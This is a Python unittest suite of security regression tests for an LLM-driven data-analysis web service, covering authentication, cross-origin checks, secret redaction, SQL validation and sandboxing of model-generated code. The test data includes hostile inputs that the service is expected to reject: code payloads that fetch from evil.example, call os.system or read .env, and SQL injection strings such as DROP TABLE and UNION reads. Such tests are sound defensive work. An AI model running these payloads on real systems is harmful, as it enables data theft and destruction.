"""Phase 1 adversarial regressions. No live credentials, DB or providers used."""
import json
import os
from pathlib import Path
import unittest
from unittest.mock import Mock, patch

import pandas as pd
import requests

import data_analysis_ollama as service
from security_controls import authenticate, redact, verify_database_permissions


USERS = {
    'alice': {'token': 'a' * 48, 'role': 'analyst'},
    'bob': {'token': 'b' * 48, 'role': 'analyst'},
    'admin': {'token': 'c' * 48, 'role': 'admin'},
}
AUTH_ENV = {'INSIGHTBOT_AUTH_TOKENS': json.dumps(USERS), 'LLM_ALLOW_EXTERNAL_DATA': 'false'}


class SecurityTests(unittest.TestCase):
    def setUp(self):
        self.env = patch.dict(os.environ, AUTH_ENV)
        self.env.start()
        self.addCleanup(self.env.stop)
        self.addCleanup(service.TASK_STORE.clear)
        self.df = pd.DataFrame({'Age': [10, 20], 'Region': ['east', 'west']})
        self.client = service.app.test_client()
        self.headers = {'Authorization': 'Bearer ' + USERS['alice']['token']}
        self.loader = patch.object(service, 'ensure_data_loaded', return_value=(self.df, None))
        self.load = self.loader.start()
        self.addCleanup(self.loader.stop)

    def test_every_api_route_requires_authentication(self):
        for method, path in [('get', '/status'), ('post', '/analyze'), ('post', '/agent/run'),
                             ('post', '/refresh-data'), ('get', '/agent/task/id'), ('get', '/agent/trace/id')]:
            with self.subTest(path=path):
                response = getattr(self.client, method)(path)
                self.assertEqual(response.status_code, 401)
                self.assertEqual(response.headers['WWW-Authenticate'], 'Bearer')
        self.load.assert_not_called()
        self.assertEqual(self.client.get('/').status_code, 200)

    def test_missing_or_invalid_auth_configuration_fails_closed(self):
        for value in ['', 'not-json', '[]', '{}', '{"fixture": {"token": "tiny", "role": "analyst"}}']:
            with self.subTest(value=value), patch.dict(os.environ, {'INSIGHTBOT_AUTH_TOKENS': value}):
                self.assertEqual(self.client.get('/status', headers=self.headers).status_code, 503)

    def test_invalid_tokens_and_auth_schemes_are_rejected(self):
        for value in ['', 'Basic secret', 'Bearer wrong', 'Bearer ' + USERS['alice']['token'] + 'x', 'Bearer \u2603']:
            self.assertIsNone(authenticate(value)[0])

    def test_refresh_requires_admin_role(self):
        self.assertEqual(self.client.post('/refresh-data', headers=self.headers).status_code, 403)
        self.load.assert_not_called()
        with patch.object(service, 'last_loaded_at', None):
            response = self.client.post('/refresh-data', headers={'Authorization': 'Bearer ' + USERS['admin']['token']})
        self.assertEqual(response.status_code, 200)
        self.load.assert_called_once_with(force_reload=True)

    def test_task_and_trace_are_scoped_to_owner_and_hidden_from_others(self):
        result = self.client.post('/analyze', headers=self.headers, json={'question': 'How many rows are there?'})
        self.assertEqual(result.status_code, 200)
        for url in [result.json['task_url'], result.json['trace_url']]:
            self.assertEqual(self.client.get(url, headers=self.headers).status_code, 200)
            self.assertNotIn('_owner', self.client.get(url, headers=self.headers).get_data(as_text=True))
            for user in ['bob', 'admin']:
                response = self.client.get(url, headers={'Authorization': 'Bearer ' + USERS[user]['token']})
                self.assertEqual(response.status_code, 404)

    def test_rotated_token_cannot_read_old_tasks(self):
        result = self.client.post('/analyze', headers=self.headers, json={'question': 'How many rows are there?'})
        new_users = {**USERS, 'alice': {'token': 'd' * 48, 'role': 'analyst'}}
        with patch.dict(os.environ, {'INSIGHTBOT_AUTH_TOKENS': json.dumps(new_users)}):
            self.assertEqual(self.client.get(result.json['task_url'], headers=self.headers).status_code, 401)
            self.assertEqual(self.client.get(result.json['task_url'], headers={'Authorization': 'Bearer ' + 'd' * 48}).status_code, 404)

    def test_invalid_bodies_rejected_before_database_access(self):
        for body in [None, [], ['question'], 'question', 12, {}, {'question': None}, {'question': {}},
                     {'question': []}, {'question': True}, {'question': ''}, {'question': '   '},
                     {'question': 'x' * 501}, {'question': 'bad\x00text'}, {'question': 'count rows', 'code': 'attack'}]:
            with self.subTest(body=body):
                response = self.client.post('/analyze', headers=self.headers, data=json.dumps(body), content_type='application/json')
                self.assertEqual(response.status_code, 400)
        self.load.assert_not_called()

    def test_malformed_json_content_type_and_oversized_requests(self):
        for data, content_type, expected in [('{', 'application/json', 400), ('question=x', 'text/plain', 415),
                                               ('x' * 17000, 'application/json', 413)]:
            response = self.client.post('/analyze', headers=self.headers, data=data, content_type=content_type)
            self.assertEqual(response.status_code, expected)
        self.load.assert_not_called()

    def test_cross_origin_requests_and_untrusted_hosts_rejected(self):
        for extra in [{'Origin': 'https://evil.example'}, {'Origin': 'null'}, {'Sec-Fetch-Site': 'cross-site'}]:
            self.assertEqual(self.client.get('/status', headers={**self.headers, **extra}).status_code, 403)
        self.assertEqual(self.client.get('/status', headers={**self.headers, 'Host': 'evil.example'}).status_code, 400)

    def test_security_headers_present_even_on_errors(self):
        for response in [self.client.get('/'), self.client.get('/status')]:
            self.assertEqual(response.headers['Cache-Control'], 'no-store')
            self.assertEqual(response.headers['X-Frame-Options'], 'DENY')
            self.assertEqual(response.headers['X-Content-Type-Options'], 'nosniff')
            self.assertIn("script-src 'self'", response.headers['Content-Security-Policy'])

    def test_raw_exception_and_secrets_not_returned(self):
        with patch.dict(os.environ, {'DB_PASSWORD': 'sensitive-password'}), patch.object(service, 'run_agent', side_effect=RuntimeError('sensitive-password traceback')):
            result = self.client.post('/analyze', headers=self.headers, json={'question': 'Count rows'})
        self.assertEqual(result.status_code, 500)
        self.assertNotIn('sensitive', result.get_data(as_text=True))
        self.assertNotIn('traceback', result.get_data(as_text=True))

    def test_nested_response_and_trace_redaction(self):
        with patch.dict(os.environ, {'GEMINI_API_KEYS': 'secret-first,secret-second', 'DB_PASSWORD': 'private-password'}):
            result = redact({'secret-first': ['private-password', 'secret-second', USERS['alice']['token']]})
        self.assertEqual(result, {'[REDACTED]': ['[REDACTED]'] * 3})

    def test_generated_code_cannot_write_read_network_or_introspect(self):
        payloads = ["df.to_csv('stolen.csv')", "pd.read_pickle('https://evil.example/pickle')",
                    "pd.io.common.os.system('echo bad')", 'df.__class__.__mro__',
                    "plt.savefig('stolen.png')", 'while True: pass', 'print(1)', None,
                    "json.load(open('.env'))", "sns.load_dataset('remote')"]
        with patch.object(Path, 'write_text', side_effect=AssertionError('Must not write')), patch('requests.get', side_effect=AssertionError('Must not connect')):
            for code in payloads:
                with self.subTest(code=code):
                    self.assertFalse(service.execute_code_safely(code, self.df)['success'])
        self.assertNotIn('python_analysis_tool', service.TOOLS)

    def test_only_explicit_sql_grammar_and_dataset_allowed(self):
        for query in ['SELECT * FROM dbo.AnalyticsRecords', 'SELECT TOP 25 [Age] FROM [dbo].[AnalyticsRecords]', 'SELECT COUNT(*), AVG(Age) FROM dbo.AnalyticsRecords']:
            self.assertTrue(service.validate_sql(query)[0], query)
        for query in [None, 7, [], '', 'SELECT * FROM dbo.AnalyticsRecords; DROP TABLE dbo.AnalyticsRecords',
                      'SELECT Age INTO stolen FROM dbo.AnalyticsRecords', 'SELECT * FROM sys.sql_logins',
                      'SELECT * FROM other.dbo.AnalyticsRecords', 'SELECT * FROM dbo.AnalyticsRecords UNION SELECT * FROM secret',
                      "SELECT dbo.run_command('x') FROM dbo.AnalyticsRecords", 'SELECT * FROM dbo.AnalyticsRecords --comment',
                      'SELECT/**/ * FROM dbo.AnalyticsRecords', 'SELECT * FROM dbo.AnalyticsRecords WITH (UPDLOCK)',
                      'SELECT TOP 99999 * FROM dbo.AnalyticsRecords', "SELECT * FROM OPENROWSET('x')", 'SELECT * FROM dbo.AnalyticsRecords;']:
            with self.subTest(query=query): self.assertFalse(service.validate_sql(query)[0])

    def test_external_model_transfer_disabled_by_default(self):
        with patch('llm_fallback.requests.post') as post:
            result = service.llm_client._call('private question')
        self.assertIsNotNone(result[1])
        post.assert_not_called()

    def test_provider_redirects_cannot_forward_api_credentials(self):
        with patch.dict(os.environ, {'LLM_ALLOW_EXTERNAL_DATA': 'true', 'GEMINI_API_KEYS': '', 'GROQ_API_KEY': '', 'GROQ_API_KEYS': ''}), patch('llm_fallback.requests.post') as post:
            post.return_value = Mock(status_code=302, headers={})
            client = service.GeminiClient('synthetic-key', 'models/test', 1)
            text, error = client._call('test')
            self.assertIsNone(text)
            self.assertIsNotNone(error)
            self.assertIs(post.call_args.kwargs['allow_redirects'], False)

    def test_model_json_parser_rejects_code_and_unexpected_fields(self):
        client = service.GeminiClient(None, 'models/test', 1)
        for text, expected in [('print(1)', False), ('[]', False), ('{"analysis_spec":{},"code":"attack"}', False),
                               ('{"analysis_spec":{"operation":"count_rows"}}', True)]:
            with self.subTest(text=text), patch.object(client, '_call', return_value=(text, None)):
                spec, error = client.build_analysis('Count rows', 'schema')
                self.assertEqual(error is None, expected)

    def test_dataset_summary_and_profile_do_not_include_sample_rows(self):
        df = pd.DataFrame({'Name': ['sensitive-student-name'], 'Age': [20]})
        self.assertNotIn('sensitive-student-name', service.build_dataset_summary(df))
        state = service.AgentState('test', 'count rows')
        self.assertNotIn('sample_rows', service.dataset_profile_tool(state, {}, df).data)

    def test_model_plan_is_validated_and_computed_without_code(self):
        state = service.AgentState('test', 'Sum Age')
        for spec, expected in [({'operation': 'sum', 'value_column': 'Age'}, True),
                               ({'operation': 'eval', 'value_column': 'Age'}, False),
                               ({'operation': 'sum', 'value_column': 'Age', 'code': 'attack'}, False),
                               ({'operation': 'sum', 'value_column': 'Missing'}, False),
                               ({'operation': 'sum', 'value_column': 'Age', 'filters': [{'column': 'Age', 'operator': '__class__', 'value': 1}]}, False)]:
            with self.subTest(spec=spec), patch.object(service.llm_client, 'build_analysis', return_value=(spec, None)):
                result = service.structured_analysis_tool(state, {}, self.df)
                self.assertEqual(result.success, expected)
                if expected: self.assertEqual(result.data['value'], 30)

    def test_invalid_decisions_and_extra_tool_arguments_rejected(self):
        for decision in [None, [], 'text', {'action': []}, {'action': 'tool', 'tool_name': []},
                         {'action': 'tool', 'tool_name': 'python_analysis_tool'}, {'action': 'tool', 'tool_name': 'statistics_tool', 'arguments': []}]:
            self.assertFalse(service.valid_decision(decision))
        state = service.AgentState('test', 'count rows')
        self.assertFalse(service.run_tool(state, 'statistics_tool', {'code': 'attack'}, self.df).success)


class DatabasePermissionTests(unittest.TestCase):
    def setUp(self):
        config = patch.multiple(service, DB_SERVER='test-server', DB_NAME='test-database', DB_USER='test-reader', DB_PASSWORD='private-password', ENFORCE_DATABASE_PERMISSIONS=True)
        config.start()
        self.addCleanup(config.stop)

    def connection(self, server=None, database=None, dataset=None, others=None, delegates=None):
        conn = Mock()
        conn.cursor.return_value.fetchall.side_effect = [
            [(p,) for p in (server if server is not None else ['CONNECT SQL'])],
            [(p,) for p in (database if database is not None else ['CONNECT'])],
            [(p,) for p in (dataset if dataset is not None else ['SELECT'])],
            others or [], delegates or []]
        return conn

    def test_dedicated_read_only_account_accepted_and_cursor_closed(self):
        conn = self.connection()
        verify_database_permissions(conn)
        conn.cursor.return_value.close.assert_called_once()

    def test_excessive_missing_and_inherited_permissions_rejected(self):
        for config in [dict(server=['CONTROL SERVER']), dict(database=['CONNECT', 'SELECT']),
                       dict(database=['CONTROL']), dict(dataset=['SELECT', 'UPDATE']),
                       dict(dataset=[]), dict(others=[('EXECUTE',)]), dict(delegates=[('SELECT',)]),
                       dict(server=[])]:
            with self.subTest(config=config):
                conn = self.connection(**config)
                with self.assertRaises(PermissionError): verify_database_permissions(conn)
                conn.cursor.return_value.close.assert_called_once()

    def test_permission_probe_failure_prevents_reads_and_closes_connection(self):
        conn = self.connection()
        conn.cursor.return_value.execute.side_effect = requests.ConnectionError('private-password')
        with patch.object(service.pymssql, 'connect', return_value=conn), patch.object(service.pd, 'read_sql') as read:
            _, error = service.connect_and_fetch_data()
        self.assertNotIn('private-password', error)
        read.assert_not_called()
        conn.close.assert_called_once()

    def test_sql_and_initial_load_both_enforce_permissions(self):
        for entry in ['load', 'query']:
            conn = self.connection(database=['CONTROL'])
            with patch.object(service.pymssql, 'connect', return_value=conn), patch.object(service.pd, 'read_sql') as read:
                if entry == 'load': service.connect_and_fetch_data()
                else: service.sql_query_tool(service.AgentState('test', 'count'), {'query': 'SELECT * FROM dbo.AnalyticsRecords'}, pd.DataFrame())
            read.assert_not_called()
            conn.close.assert_called_once()

    def test_database_connections_require_encryption(self):
        conn = self.connection()
        with patch.object(service.pymssql, 'connect', return_value=conn) as connect, patch.object(service.pd, 'read_sql', return_value=pd.DataFrame()):
            _, error = service.connect_and_fetch_data()
        self.assertIsNone(error)
        self.assertEqual(connect.call_args.kwargs['encryption'], 'require')
        from database_tls import configure_database_tls
        with patch.dict(os.environ,{'DB_TRUST_SERVER_CERTIFICATE':'false','DB_CA_FILE':'','DB_CERTIFICATE_HOSTNAME':''}):
            path,_=configure_database_tls()
        config = Path(path).read_text()
        self.assertIn('ca file = system', config)
        self.assertIn('check certificate hostname = yes', config)


if __name__ == '__main__':
    unittest.main()
